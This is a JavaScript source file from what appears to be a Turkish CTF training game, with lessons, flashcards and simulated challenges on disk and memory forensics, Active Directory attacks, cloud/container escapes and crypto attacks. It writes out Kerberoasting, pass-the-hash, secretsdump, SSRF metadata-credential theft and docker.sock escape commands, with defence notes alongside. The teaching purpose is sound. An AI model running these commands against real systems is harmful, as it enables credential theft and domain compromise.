/* SIBER//CTF v3 — BÖLÜM 13-16: Adli Bilişim, Active Directory, Bulut & Konteyner, İleri Kripto */
'use strict';
RANKS.push({xp:6000,name:'Siber Komutan',icon:'🛰️'},{xp:8500,name:'Baş Ajan',icon:'🌌'});
TIPS.push(
'Silinen dosya gitmez: fls ile inode bul, icat ile kurtar. Disk imajı zaman makinesidir.',
'NTLM hash = parola eşdeğeri. Kırmana gerek yok; Pass-the-Hash ile doğrudan kullan.',
'Kerberoast: TGS bileti çevrimdışı kırılır. Ağ tek paket görür, saatlerce sözlük denersin.',
'Bulut metadata (169.254.169.254) SSRF ile okunursa geçici kimlik bilgisi ele geçer.',
'docker.sock konteynerde mount edilmişse kaçış bir komut uzakta: -v /:/host.',
'RSA küçük asallarla oyuncaktır: n factor edilir, phi hesaplanır, d çıkar, mesaj okunur.',
'MD5(secret||msg) uzatılabilir: secret bilinmeden mesajın SONUNA ekleme yapılabilir (hashpump).',
'Aynı keystream iki mesajda kullanılırsa: C1⊕C2 = M1⊕M2. Bilinen metin diğerini açar.'
);
ACHIEVEMENTS.push(
{id:'forensics1',icon:'🧾',name:'Adli Analist',desc:'Bir Adli Bilişim görevini tamamla.'},
{id:'ad1',icon:'🏢',name:'Domain Avcısı',desc:'Bir Active Directory görevini tamamla.'},
{id:'cloud1',icon:'☁️',name:'Bulut Korsanı',desc:'Bir Bulut/Konteyner görevini tamamla.'},
{id:'crypto2',icon:'🧮',name:'Matematikçi',desc:'Bir İleri Kripto görevini tamamla.'},
{id:'grand16',icon:'🌌',name:'Tam Spektrum',desc:'13-16. bölümlerin tümünü tamamla.'},
{id:'cmd250',icon:'⌨️',name:'Klavye Şövalyesi',desc:'Toplam 250 komut çalıştır.'},
{id:'cards100',icon:'🃏',name:'Bilgi Kâhini',desc:'100 flashcard tekrarı tamamla.'}
);
GLOSSARY.push(
['Fls / icat','Sleuthkit: disk imajında girdi listele / inode içeriğini kurtar. Silinen dosya geri gelir.'],
['MFT','NTFS ana dosya tablosu. Silinen kayıt hemen yok olmaz; adli altın madeni.'],
['Volatility','Bellek imajı analizi: süreçler, ağ bağlantıları, dosya kalıntıları (vol3).'],
['Timeline','Olayları zamana dizmek: saldırının hikayesini kronoloji kurar.'],
['Kerberoasting','SPNli hesabın TGS biletini isteyip çevrimdışı kırmak (hashcat -m 13100).'],
['SPN','Service Principal Name: servisin domain hesabına eşlenmesi. Kerberoast hedefi.'],
['Pass-the-Hash','NTLM hash ile parola bilmeden kimlik doğrulama. Hash = parola eşdeğeri.'],
['secretsdump','NTDS.dit / SAM / LSA sırlarını döken araç (impacket).'],
['BloodHound','AD ACL ilişkilerini grafikleyip saldırı yolu bulan araç.'],
['GenericAll / WriteDACL','AD ACL hakları: nesne üzerinde tam kontrol / izinleri değiştirme → yükseltme yolu.'],
['SSRF','Sunucuyu istemci yerine istek attırma. İç adresler (metadata!) okunur.'],
['IMDS / 169.254.169.254','Bulut instance metadata servisi. Geçici IAM kimlik bilgisi burada.'],
['IMDSv2','Token zorunlu metadata sürümü — SSRF saldırısını büyük ölçüde keser.'],
['docker.sock','Docker daemon soketi. Konteynerde erişilebilirse host ele geçer.'],
['RSA','n=p·q, φ=(p-1)(q-1), e·d≡1 mod φ. Küçük asal = kırık RSA.'],
['Length extension','MD5/SHA1 durum devamı: secret bilinmeden hash uzatma (hashpump).'],
['Nonce reuse','Akış şifresinde aynı keystream iki kez: C1⊕C2 = M1⊕M2.'],
['ECB','Blok şifrede desen sızdıran mod. Penguen testi: şifreli penguen hâlâ penguen.']
);
FLASHCARDS.push(
{id:'f59',f:'Silinen dosya nasıl kurtarılır?',b:'fls disk.img → silinen girdinin inode numarası → icat disk.img <inode>.',t:'terminal'},
{id:'f60',f:'vol3 ile şüpheli süreç avı?',b:'windows.pslist (sahte ad svch0st!), windows.netscan (C2 bağlantısı), windows.filescan.',t:'ag'},
{id:'f61',f:'Kerberoasting neden sessizdir?',b:'TGS istemi normal trafik; kırma çevrimdışı. Ağda kaba kuvvet izi yok.',t:'red'},
{id:'f62',f:'Pass-the-Hash mantığı?',b:'NTLM hash parola eşdeğeridir; kırmeden -H ile doğrudan kimlik doğrula.',t:'red'},
{id:'f63',f:'BloodHound ne bulur?',b:'ACL saldırı yolu: GenericAll → ForceChangePassword → WriteDACL → Domain Admin.',t:'red'},
{id:'f64',f:'SSRF ile bulutta ilk hedef?',b:'http://169.254.169.254/latest/meta-data/iam/security-credentials/ → geçici IAM anahtarı.',t:'web'},
{id:'f65',f:'IMDSv2 neyi engeller?',b:'PUT ile token zorunlu kılar; basit SSRF GET istekleri metadata okuyamaz.',t:'web'},
{id:'f66',f:'docker.sock konteynerde ise?',b:'docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/root/flag.txt → host.',t:'red'},
{id:'f67',f:'RSA anahtar matematiği?',b:'n=p·q, φ=(p-1)(q-1), d=e⁻¹ mod φ. Küçük n factor edilir → d çıkar.',t:'kripto'},
{id:'f68',f:'MD5 length extension şartı?',b:'MD5(secret||msg) bilinen hash + msg + secret UZUNLUĞU. Secret gerekmez (hashpump).',t:'kripto'},
{id:'f69',f:'Nonce reuse saldırısı?',b:'C1⊕C2 = M1⊕M2. Bilinen M2 ile M1 = C1⊕C2⊕M2.',t:'kripto'},
{id:'f70',f:'ECB neden tehlikeli?',b:'Aynı blok → aynı şifreli blok; desen sızar. CBC/GCM + benzersiz IV kullan.',t:'kripto'}
);
INTENTS.push(
{id:'i27',label:'Silinen dosyaları listele',cmd:'fls {imaj}',desc:'Disk imajında silinen girdileri * ile gösterir, inode verir.',flags:[],params:[['imaj','disk.img']]},
{id:'i28',label:'Silinen dosyayı kurtar',cmd:'icat {imaj} {inode}',desc:'inode içeriğini okur ve /kurtarilan_<inode>.txt olarak kaydeder.',flags:[],params:[['imaj','disk.img'],['inode','42']]},
{id:'i29',label:'Bellekte süreçleri listele',cmd:'vol3 -f {imaj} windows.pslist',desc:'Sahte sistem süreçlerini (svch0st!) yakala.',flags:[['-f','imaj dosyası']],params:[['imaj','mem.raw']]},
{id:'i30',label:'Kerberoast bileti al',cmd:'cme smb {host} -u {kullanici} -p {parola} --kerberoasting',desc:'SPNli hesabın TGS biletini /tgs.txt olarak döker.',flags:[['--kerberoasting','TGS iste']],params:[['host','10.0.0.10'],['kullanici','ajan'],['parola','Ajan!2026']]},
{id:'i31',label:'Hash ile geç (PtH)',cmd:'cme smb {host} -u {kullanici} -H {ntlm}',desc:'Parola kırmadan NTLM hash ile kimlik doğrula.',flags:[['-H','NTLM hash']],params:[['host','10.0.0.10'],['kullanici','svc_backup'],['ntlm','<hash>']]},
{id:'i32',label:'Metadata SSRF dene',cmd:'curl "{url}?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/{rol}"',desc:'Sunucuya iç adresi okutur; IAM kimlik bilgisi döner.',flags:[],params:[['url','http://bulut.local/cek'],['rol','siber-role']]},
{id:'i33',label:'S3 kovası listele',cmd:'aws s3 ls s3://{kova} --no-sign-request',desc:'Herkese açık kovayı anonim listele.',flags:[['--no-sign-request','anonim']],params:[['kova','siber-public']]},
{id:'i34',label:'RSA anahtar üret (küçük asal)',cmd:'rsa keygen -p {p} -q {q} -e 65537',desc:'n ve d hesaplar — gerçek BigInt matematiği.',flags:[['-p','asal 1'],['-q','asal 2'],['-e','üstel']],params:[['p','1009'],['q','1013']]},
{id:'i35',label:'Hash uzatma saldırısı',cmd:'hashpump -s {hash} -d "user=ajan" -a "&admin=true" -l 16',desc:'MD5(secret||msg) durumunu devam ettirir; secret bilinmez.',flags:[['-s','bilinen hash'],['-d','orijinal veri'],['-a','eklenecek'],['-l','secret uzunluğu']],params:[['hash','<imza.txt>']]},
{id:'i36',label:'Dizin taraması (ffuf)',cmd:'ffuf -u {url}/FUZZ -w {sozluk}',desc:'Gizli yolları sözlükle dener; 200 dönenleri listeler.',flags:[['-u','FUZZ şablonu'],['-w','sözlük']],params:[['url','http://hedef.local'],['sozluk','rockyou-mini.txt']]}
);
ERRDICT.push(
{re:/geçerli bir disk imajı değil/,why:'fls/icat/foremost disk imajı (.img/.dd) bekler.',fix:'ls ile imaj dosyasını bul: fls disk.img'},
{re:/geçerli bir bellek imajı değil/,why:'vol3 -f ile bellek dökümü okunur.',fix:'vol3 -f mem.raw windows.pslist'},
{re:/bu ortamda AD hedefi yok/,why:'cme/kerbrute/secretsdump Active Directory görevi ister.',fix:'Bölüm 14 görevlerinde kullan; brifingdeki hostu hedefle.'},
{re:/kimlik doğrulama başarısız/,why:'Parola veya hash yanlış / kullanıcı yok.',fix:'kerbrute ile kullanıcı doğrula; hashid ile hash türünü kontrol et; PtH için -H kullan.'},
{re:/Docker daemon/,why:'Konteyner içindesin; daemon soketi varsayılan yerde yok.',fix:'ls -a /var/run → docker.sock varsa: docker -H unix:///var/run/docker.sock ps'},
{re:/AWS kimlik/,why:'Komut kimlik bilgisi istiyor: public kova için --no-sign-request, çalınan creds için --profile stolen.',fix:'SSRF ile /creds.json oluştur veya --no-sign-request kullan.'},
{re:/BigInt/,why:'Bu WebView BigInt desteklemiyor (çok eski).',fix:'Android System WebView / Chrome güncellemesi gerekir.'},
{re:/uzatma doğrulanamadı/,why:'Hash uzatma parametreleri yanlış: secret uzunluğu veya ek veri.',fix:'hashpump -l 16 (brifingdeki uzunluk) ve -a tam ek dize; çıkan curl satırını AYNEN kullan.'}
);
CMD_DOCS.push(
['fls <imaj>','Disk imajı girdi listesi; * silinen, inode numaralı.','fls disk.img'],
['icat <imaj> <inode>','inode içeriğini kurtarır ve dosyaya yazar.','icat disk.img 42'],
['foremost -i <imaj>','İmza tabanlı dosya oyma (carving).','foremost -i disk.img'],
['vol3 -f <imaj> <eklenti>','Bellek analizi: windows.pslist / netscan / filescan / dumpfiles --pid N.','vol3 -f mem.raw windows.pslist'],
['timeline [-v] <dosya>','Olayları zamana dizer; -v ayrıntı/notları gösterir.','timeline -v timeline.log'],
['kerbrute userenum -d <domain> <dosya>','Kullanıcı adı doğrulama (ön keşif).','kerbrute userenum -d siber.local users.txt'],
['cme smb <host> -u <u> [-p|-H] ...','AD saldırı aracı: --kerberoasting, --shares, -x "komut", --chain.','cme smb 10.0.0.10 -u ajan -p Ajan!2026 --kerberoasting'],
['secretsdump <dom>/<u>:<p>@<host>','NTDS/SAM sırlarını döker (NTLM hash listesi).','secretsdump siber.local/ajan:Ajan!2026@10.0.0.10'],
['bloodhound -c All / --path','AD ilişki toplama / saldırı yolu özeti.','bloodhound --path'],
['aws s3 ls|cp / sts / iam','Bulut CLI simülasyonu; --no-sign-request veya --profile stolen.','aws s3 ls s3://siber-public --no-sign-request'],
['docker [-H unix:///var/run/docker.sock] ps|run','Konteyner daemon; soket varsa host kaçışı.','docker -H unix:///var/run/docker.sock run -v /:/host alpine cat /host/root/flag.txt'],
['kubectl get secrets','K8s secret dökümü (simülasyon).','kubectl get secrets -o yaml'],
['factor <n>','Tam sayıyı asal çarpanlara ayırır (küçük RSA kırma).','factor 1022117'],
['rsa keygen|enc|dec','GERÇEK RSA (BigInt): -p -q -e / -n -e -m / -n -d -c.','rsa dec -n 1022117 -d <d> -c cipher.txt'],
['hashpump -s <hash> -d <veri> -a <ek> -l <len>','MD5 length extension — secret bilinmeden uzatma.','hashpump -s <hash> -d "user=ajan" -a "&admin=true" -l 16'],
['xor2 -c1 <hex> -c2 <hex> -m <bilinen>','Nonce reuse: C1⊕C2⊕M2 = M1.','xor2 -c1 c1.hex -c2 c2.hex -m bilinen.txt'],
['hash <md5|sha1|sha256|ntlm> <metin>','Gerçek hash hesabı.','hash md5 merhaba'],
['base32 [-d] <metin|dosya>','Base32 (RFC4648) kodla/çöz.','base32 -d kod.txt'],
['rot47 <metin>','ASCII 33-126 arası 47 kaydırma.','rot47 mesaj.txt'],
['vigenere -k <anahtar> [-d] <metin>','Vigenere çok alfabeli kaydırma.','vigenere -k ANAHTAR -d sifre.txt'],
['ffuf -u <url/FUZZ> -w <sözlük>','Dizin/dosya kaba kuvvet keşfi (gürültülü).','ffuf -u http://hedef.local/FUZZ -w rockyou-mini.txt'],
['sqlmap -u <url> --forms','SQLi otomatik tarama simülasyonu (ÇOK gürültülü).','sqlmap -u http://hedef.local/giris --forms'],
['tree [dizin]','Dizin ağacını çizerek listeler.','tree /arsiv'],
['stat <dosya>','Dosya üstverisi: boyut, tür, izin, SUID.','stat /usr/bin/python3'],
['which <komut>','Komutun simüle yolu.','which nmap'],
['sort / uniq / tee','Sırala / tekilleştir / hem yaz hem dosyaya kaydet.','cat log | sort | uniq'],
['nc <host> <port>','Banner grab / bağlantı testi (simülasyon).','nc 10.0.0.10 445'],
['grep -n / -c / -v','Satır numaralı / sayılı / ters eşleşme (v3 genişletme).','grep -n SIBER gunluk.txt'],
['cat -n <dosya>','Satır numaralı okuma (kod denetimi için).','cat -n /kaynak/auth.py']
);
Object.assign(SCT.CH_TAGS,{c13:['terminal','ag'],c14:['red','ag'],c15:['web','red'],c16:['kripto']});
ROCKYOU_MINI.push('Kahve!2026','Ajan!2026');

/* ================= BÖLÜM 13: ADLİ BİLİŞİM ================= */
CHAPTERS.push({
id:'c13',no:13,title:'Adli Bilişim',sub:'Disk, bellek, zaman çizelgesi',icon:'🧾',color:'var(--cyan)',
brief:'Saldırı bitti, şimdi kanıt konuşacak. Silinen dosya silinmez; bellek yalan söylemez; kronoloji hikâyeyi kurar. Adli bilişim: sabır + yöntem.',
lessons:[
{id:'c13l1',title:'Disk İmajı & Silinen Dosyalar',html:`
<h4>Silme ne yapar?</h4>
<p>İşletim sistemi "sil" deyince veri baytları değil, <b>kayıt işaretleri</b> kaldırılır. İçerik, üzerine yazılana kadar diskte yaşar. Adli analiz bu yüzden <b>imaj</b> (birebir kopya) üzerinde yapılır — orijinal kanıt asla değiştirilmez.</p>
<pre class="code">fls disk.img          # girdi listesi (* = silinen, başta inode)
icat disk.img 42      # 42 numaralı inode'u kurtar
foremost -i disk.img  # imza tabanlı oyma (carving)</pre>
<div class="co co-info"><b>MANTIK</b>fls dosya sistemi kaydını okur (MFT/FAT); icat ham inode içeriğini getirir. foremost ise dosya sistemi bozuksa imza baytlarına göre oyarak çıkarır. Üçü farklı katman, üçü de gerekli.</div>
<h4>Gerçek hayatta</h4>
<p>Sleuthkit + Autopsy, FTK Imager, dd ile imaj alma, write-blocker. Kanıt zinciri (chain of custody): hash al, dokunma, kaydet.</p>`},
{id:'c13l2',title:'Bellek Analizi & Zaman Çizelgesi',html:`
<h4>RAM neden altın?</h4>
<p>Diskte şifreli olan şey bellekte açık olabilir: çalışan zararlı, C2 bağlantısı, anahtarlar, parola kalıntıları. <b>vol3</b> bellek dökümünü yapılandırılmış tablolarla okur.</p>
<pre class="code">vol3 -f mem.raw windows.pslist    # süreçler (sahte ad avı!)
vol3 -f mem.raw windows.netscan   # ağ bağlantıları (C2!)
vol3 -f mem.raw windows.filescan  # dosya nesneleri
vol3 -f mem.raw windows.dumpfiles --pid 31337</pre>
<div class="co co-warn"><b>SAHTE SİSTEM SÜRECİ</b>svchost.exe doğrudur; <b>svch0st.exe</b> (sıfırlı) taklittir. Ebeveyn-çocuk ilişkisi de konuşur: explorer.exe normalde svchost doğurmaz.</div>
<h4>Zaman çizelgesi</h4>
<p>Olayları kronolojiye diz: ilk erişim → kalıcılık → toplama → sızdırma. <code>timeline -v</code> ayrıntıları açar. Gerçekte: log2timeline/plaso, mactime. Tek olay şüpheli; <b>dizi</b> kanıttır.</p>`}
],
quiz:[
{q:'fls çıktısında * işareti ne demek?',o:['Çalıştırılabilir','Silinen girdi','Şifreli','Sistem dosyası'],a:1,w:'* silinmiş ama kurtarılabilir girdiyi işaretler; inode ile icat içeriği getirir.'},
{q:'svch0st.exe (sıfırlı) neden şüpheli?',o:['Çok RAM kullanır','Meşru svchost adının taklidi (typosquatting)','İmzasız her dosya zararlıdır','System altında çalışır'],a:1,w:'Zararlılar meşru sistem süreci adlarını harf/rakam değiştirerek taklit eder.'},
{q:'Zaman çizelgesinin gücü nedir?',o:['Dosyaları şifreler','Olay dizisi saldırı hikâyesini kanıtlar','Hash kırar','Port kapatır'],a:1,w:'Kronoloji: ilk erişim → yükseltme → sızdırma. Tek gösterge değil, dizi karar verir.'}
],
challenges:[
{id:'c13q1',title:'Silinen Kanıt',diff:3,xp:250,flag:'SIBER{silinen_dosya_kurtarildi}',
story:'Şüphelinin diski imajlandı. Rapor dosyası "silinmiş" — ama imajda her şey durur. Dosya sistemi kaydını oku, inode ile içeriği kurtar.',
objectives:['İmajdaki girdileri listele','Silinen dosyanın inode\'unu bul','İçeriği kurtar ve flag\'i gönder'],
hints:['fls disk.img — silinen girdiler * ile işaretli, başta inode numarası var.','rapor_silindi.txt silinmiş; inode 42. icat disk.img 42 içeriği getirir.','icat çıktısındaki flag\'i submit et. Kurtarılan dosya /kurtarilan_42.txt olarak da kaydedilir.'],
solution:`<h4>Adım adım</h4><pre class="code">fls disk.img
icat disk.img 42
cat /kurtarilan_42.txt
submit SIBER{silinen_dosya_kurtarildi}</pre>
<h4>Mantık</h4><p>Silme, MFT kaydını "boş" işaretler; veri alanı üzerine yazılana kadar durur. <b>fls</b> kayıtları (silinenler dahil) listeler, <b>icat</b> inode'un ham içeriğini okur. foremost alternatif yol: imza oyarak çıkarır.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>Autopsy bu ikisini GUI'de yapar. Kanıt imajı önce hash'lenir (SHA256), analiz kopyada yapılır; orijinal mühürlenir.</div>`,
setup(E){
E.file('/disk.img','....NTFS imaj (simulasyon)....',{magic:'img',
disk:{entries:[{n:'belgeler',t:'d',i:5},{n:'notlar.txt',t:'f',i:7},{n:'rapor_silindi.txt',t:'f',i:42,del:true},{n:'thumbs.db',t:'f',i:9}]},
inodes:{7:'Rutin notlar. Temiz.',9:'Onbellek kucuk resimleri.',42:'SILINEN RAPOR — kurtarildi.\nOperasyon notu: izleri temizledim sandi.\nFlag: '+E.flag},
carve:{dir:'disk_cikti',files:{'ipucu.txt':'Oyma notu: silinen rapor inode 42. icat ile kurtar.'}}});
E.file('/beni_oku.txt','ADLI BRIFING\nImaj: disk.img\nArac: fls / icat / foremost\nHedef: silinen raporu kurtar.');
}},
{id:'c13q2',title:'Bellekte İz',diff:3,xp:250,flag:'SIBER{bellek_yalan_soyler}',
story:'Disk temizlendi ama RAM yakalandı. Zararlı hâlâ orada: sahte sistem süreci, C2 bağlantısı ve bir dosya kalıntısı. Volatility ile konuş.',
objectives:['Süreçleri tara, taklidi bul','Ağ bağlantısıyla doğrula','Dosyayı dök ve flag\'i gönder'],
hints:['vol3 -f mem.raw windows.pslist — svch0st.exe (sıfırlı!) PID 31337. netscan ile C2 doğrula.','windows.filescan → flag.txt nesnesi PID 31337 altında.','vol3 -f mem.raw windows.dumpfiles --pid 31337 → /cikti/flag.txt. cat ile oku.'],
solution:`<h4>Adım adım</h4><pre class="code">vol3 -f mem.raw windows.pslist
vol3 -f mem.raw windows.netscan
vol3 -f mem.raw windows.filescan
vol3 -f mem.raw windows.dumpfiles --pid 31337
cat /cikti/flag.txt</pre>
<h4>Mantık</h4><p>pslist taklit adı verir (svch<b>0</b>st), netscan aynı PID'in 185.220.101.7:8443'e bağlı olduğunu kanıtlar — iki bağımsız gösterge. filescan dosya nesnesini bulur, dumpfiles bellekten diske döker. Zincir: ad → bağlantı → dosya.</p>
<div class="co co-warn"><b>SAVUNMA</b>EDR ebeveyn-çocuk anomalisini ve imzasız sistem-adı süreçleri yakalar. Bellek dökümü müdahalede ilk adımdır: zararlı diskte yoksa RAM'dedir.</div>`,
setup(E){
E.file('/mem.raw','....RAM dump (simulasyon)....',{magic:'raw',mem:{
ps:[{pid:4,name:'System',ppid:0},{pid:620,name:'explorer.exe',ppid:508},{pid:2100,name:'chrome.exe',ppid:620},{pid:31337,name:'svch0st.exe',ppid:620,susp:true}],
nets:[{pid:2100,local:'10.0.0.2:52100',remote:'142.250.1.1:443',state:'ESTABLISHED'},{pid:31337,local:'10.0.0.2:52311',remote:'185.220.101.7:8443',state:'ESTABLISHED'}],
files:[{pid:31337,path:'\\Device\\HarddiskVolume2\\Users\\ajan\\AppData\\flag.txt',data:'Bellekten dokuldu. C2: 185.220.101.7:8443\nFlag: '+E.flag}]}});
E.file('/beni_oku.txt','ADLI BRIFING\nBellek: mem.raw\nArac: vol3 (pslist/netscan/filescan/dumpfiles)\nIpucu: sistem sureci adlarini HARF HARF oku.');
}},
{id:'c13q3',title:'Zaman Çizelgesi',diff:3,xp:250,flag:'SIBER{kronoloji_kanit}',
story:'Loglar karışık sırada geldi. Saldırının hikâyesini kronoloji kurar: ilk erişim, yükseltme, toplama, sızdırma. EXFIL anını bul — ayrıntısında flag var.',
objectives:['Olayları zamana diz','Sızdırma (EXFIL) olayını tespit et','Ayrıntıdaki flag\'i gönder'],
hints:['timeline timeline.log olayları sıralar; etiketlere bak: ACCESS, PRIVESC, COLLECT, EXFIL.','timeline -v timeline.log ayrıntıları açar — EXFIL satırının notunda flag var.','Panel yolu: ⏱️ Zaman Çizelgesi → EXFIL olayına dokun → işaretle → flag dosyaya yazılır.'],
solution:`<h4>Adım adım</h4><pre class="code">timeline timeline.log
timeline -v timeline.log
submit SIBER{kronoloji_kanit}</pre>
<h4>Mantık</h4><p>Karışık logda desen kaybolur; sıralı çizelgede saldırı evreleri okunur: 03:12 ACCESS (kaba kuvvet) → 03:14 PRIVESC → 03:16 COLLECT (zip) → 03:18 EXFIL (dış IP'ye POST). Sızdırma anı hem etkiyi hem IOC'u verir.</p>
<div class="co co-info"><b>GERÇEK HAYAT</b>log2timeline/plaso süper timeline üretir (disk+log+bellek tek çizelge). Mavi takım raporu bu kronoloji üzerine yazılır.</div>`,
setup(E){
const ev=[
{ts:'2026-12-15 03:18:02',label:'Dis IPye 42MB POST /upload',tag:'EXFIL',detail:'Hedef 185.220.101.7 — arsiv.zip sizdirildi.\nFlag: '+E.flag},
{ts:'2026-12-15 03:12:44',label:'214 basarisiz SSH + 1 kabul',tag:'ACCESS',detail:'Kaynak 185.220.101.7, hesap deploy.'},
{ts:'2026-12-15 03:16:10',label:'arsiv.zip olusturuldu (42MB)',tag:'COLLECT',detail:'C:\\Veri altinda toplu sikistirma.'},
{ts:'2026-12-15 03:14:01',label:'sudo ile /etc/shadow okundu',tag:'PRIVESC',detail:'deploy → root gecisi.'},
{ts:'2026-12-15 03:10:00',label:'Rutin yedek cron',tag:'NOISE',detail:'Temiz zamanlanmis gorev.'},
{ts:'2026-12-15 03:19:30',label:'Oturum kapandi',tag:'CLEANUP',detail:'Saldirgan iz silmeye calisti.'}];
E.file('/timeline.log',ev.map(x=>x.ts+'|'+x.label+'|'+x.tag+'|'+x.detail).join('\n'));
E.set('timeline',{file:'/timeline.log',events:ev,flag:E.flag});
E.file('/beni_oku.txt','ADLI BRIFING\nLog: timeline.log (karisik sirada)\nArac: timeline [-v] veya ⏱️ panel\nHedef: EXFIL anini bul.');
}}
]
});

/* ================= BÖLÜM 14: ACTIVE DIRECTORY ================= */
CHAPTERS.push({
id:'c14',no:14,title:'Active Directory',sub:'Kerberoast, PtH, ACL yolları',icon:'🏢',color:'var(--red)',
brief:'Kurumsal ağın kalbi AD\'dir. Kerberos biletleri, NTLM hash\'leri ve ACL grafikleri — hepsi birer saldırı yüzeyi. Ve unutma: en gürültüsüz yol, çevrimdışı olandır.',
lessons:[
{id:'c14l1',title:'Kerberos & Kerberoasting',html:`
<h4>Kerberos 60 saniyede</h4>
<p>Domain'de parola havada gitmez; <b>bilet</b> gider. TGS (servis bileti), servisin hesap hash'iyle şifrelenir. SPN'li (servis hesabı) her kullanıcı için TGS istenebilir — istemek <b>normal trafiktir</b>.</p>
<pre class="code">kerbrute userenum -d siber.local users.txt
cme smb 10.0.0.10 -u ajan -p Ajan!2026 --kerberoasting
hashcat -m 13100 -w rockyou-mini.txt tgs.txt</pre>
<div class="co co-tip"><b>MANTIK</b>TGS bileti servisin parola hash'iyle şifreli gelir. Çevrimdışı kırarsın: ağ tek bir meşru istek görür, saatlerce sözlük denemesi OLMAZ. Hydra'nın tam tersi felsefe.</div>
<h4>Savunma</h4>
<p>Servis hesaplarına 25+ karakter rastgele parola veya <b>gMSA</b> (group managed service account). AES biletleri RC4'ten zor kırılır. Honey SPN ile tuzak.</p>`},
{id:'c14l2',title:'Pass-the-Hash & ACL Saldırı Yolları',html:`
<h4>Hash = parola eşdeğeri</h4>
<p>NTLM kimlik doğrulaması hash ile yapılır. Hash ele geçtiyse <b>kırmaya gerek yok</b>: doğrudan kullan (Pass-the-Hash).</p>
<pre class="code">secretsdump siber.local/ajan:Ajan!2026@10.0.0.10
cme smb 10.0.0.10 -u svc_backup -H &lt;ntlm&gt; -x "type C:\\flag.txt"</pre>
<h4>BloodHound: grafik düşünmek</h4>
<p>AD izinleri (ACL) bir grafiktir. Kenarlar: <b>GenericAll</b> (tam kontrol), <b>ForceChangePassword</b>, <b>WriteDACL</b> (izinleri değiştir). Düşük yetkili kullanıcıdan Domain Admin'e giden yol çoğu domain'de VARDIR.</p>
<pre class="code">bloodhound -c All
bloodhound --path</pre>
<div class="co co-danger"><b>ETİK</b>Bu teknikler yalnızca yazılı izinli pentest/kendi lab'ında. Gerçek domain'e izinsiz denemek suçtur.</div>`}
],
quiz:[
{q:'Kerberoasting neden düşük izlidir?',o:['Ağ hiç kullanılmaz','TGS istemi meşru trafik; kırma çevrimdışı','Parola havada gider','IDS kapalıdır'],a:1,w:'Bilet istemek normaldir; sözlük saldırısı senin makinende, ağda değil.'},
{q:'NTLM hash ele geçti. En hızlı yol?',o:['Mutlaka kırmak','Pass-the-Hash: hash ile doğrudan doğrula','Hash\'i silmek','Parolayı tahmin'],a:1,w:'NTLM hash parola eşdeğeridir; kırma çoğu zaman gereksiz zaman kaybı.'},
{q:'WriteDACL kenarı ne sağlar?',o:['Dosya şifreler','Nesnenin izinlerini değiştirip kendine hak verme','Port açar','Bilet yeniler'],a:1,w:'ACL yazabilen, kendine GenericAll verir → yükseltme yolu.'}
],
challenges:[
{id:'c14q1',title:'Kerberoast',diff:3,xp:250,flag:'SIBER{kerberoast_bileti}',
story:'Domain\'e düşük yetkili ajan hesabıyla girdin. SPN\'li servis hesabı svc_sql duruyor. Biletini iste, çevrimdışı kır, servisin yetkisiyle flag\'i oku. Ağ gürültü duymayacak.',
objectives:['Kullanıcıları doğrula','TGS biletini al ve kır','svc_sql ile komut çalıştır, flag\'i gönder'],
hints:['kerbrute userenum -d siber.local users.txt → svc_sql geçerli. Brifingde ajan parolası var.','cme smb 10.0.0.10 -u ajan -p Ajan!2026 --kerberoasting → /tgs.txt. hashcat -m 13100 -w rockyou-mini.txt tgs.txt','Parola kırılınca: cme smb 10.0.0.10 -u svc_sql -p <parola> -x "type C:\\flag.txt"'],
solution:`<h4>Adım adım</h4><pre class="code">kerbrute userenum -d siber.local users.txt
cme smb 10.0.0.10 -u ajan -p Ajan!2026 --kerberoasting
hashcat -m 13100 -w rockyou-mini.txt tgs.txt
cme smb 10.0.0.10 -u svc_sql -p Kahve!2026 -x "type C:\\flag.txt"</pre>
<h4>Mantık</h4><p>TGS, svc_sql'in NTLM hash'iyle şifreli gelir. hashcat -m 13100 aday parolaların NTLM'ini hesaplayıp biletle eşler (bu simülasyonda gerçek hesap). Kırılan parola servis hesabının kendisidir — flag onun erişiminde.</p>
<div class="co co-info"><b>SAVUNMA</b>gMSA + uzun rastgele servis parolası + AES. SOC: 4769 olaylarında RC4 bilet istemi anomalisi.</div>`,
setup(E){
E.file('/users.txt','administrator\nsvc_sql\nsvc_backup\nhelpdesk\najan\nmuhasebe');
E.file('/beni_oku.txt','AD BRIFING\nHost: 10.0.0.10 (DC)\nDomain: siber.local\nSenin hesabin: ajan / Ajan!2026\nHedef: SPN li servis hesabini kerberoast et.\nSozluk: rockyou-mini.txt');
E.file('/rockyou-mini.txt',ROCKYOU_MINI.join('\n'));
E.set('ad',{host:'10.0.0.10',domain:'siber.local',users:['administrator','svc_sql','svc_backup','helpdesk','ajan'],
creds:{ajan:'Ajan!2026',svc_sql:'Kahve!2026'},hashes:{},
spn:'MSSQLSvc/db.siber.local:1433',tgs:{user:'svc_sql',ntlm:CRYPTO.ntlm('Kahve!2026')},
execFlag:'C:\\flag.txt okundu (svc_sql):\nFlag: '+E.flag});
E.set('noise',{level:0});
}},
{id:'c14q2',title:'Hash ile Geç',diff:3,xp:250,flag:'SIBER{pass_the_hash}',
story:'Eski bir yedek paylaşımında NTLM hash sızdı: svc_backup. Sözlükte YOK — kırmaya çalışma. Hash\'in kendisi anahtar. Pass-the-Hash ile doğrudan geç.',
objectives:['Sızan hash\'i bul ve türünü tanı','Kırmadan hash ile doğrula','Flag\'i gönder'],
hints:['cat /paylasim/hash.txt → svc_backup NTLM. hashid ile doğrula. john denersen sözlükte yok (ders bu!).','cme smb 10.0.0.10 -u svc_backup -H <hash> — parola değil HASH ile.','cme smb 10.0.0.10 -u svc_backup -H <hash> -x "type C:\\flag.txt"'],
solution:`<h4>Adım adım</h4><pre class="code">cat /paylasim/hash.txt
hashid /paylasim/hash.txt
cme smb 10.0.0.10 -u svc_backup -H &lt;hash&gt; -x "type C:\\flag.txt"</pre>
<h4>Mantık</h4><p>NTLM challenge-response, hash'ten türetilir; sunucu parolayı değil hash eşdeğerini doğrular. Bu yüzden hash ele geçirmek = parolayı ele geçirmek. Kırma sadece insan-okunur parola isterse gerekir.</p>
<div class="co co-warn"><b>SAVUNMA</b>Credential Guard, LSA koruması, yerel admin parola rastgeleliği (LAPS), SMB imzalama, NTLM kısıtlama → Kerberos zorunlu.</div>`,
setup(E){
const h=CRYPTO.ntlm('Yedek!2026');
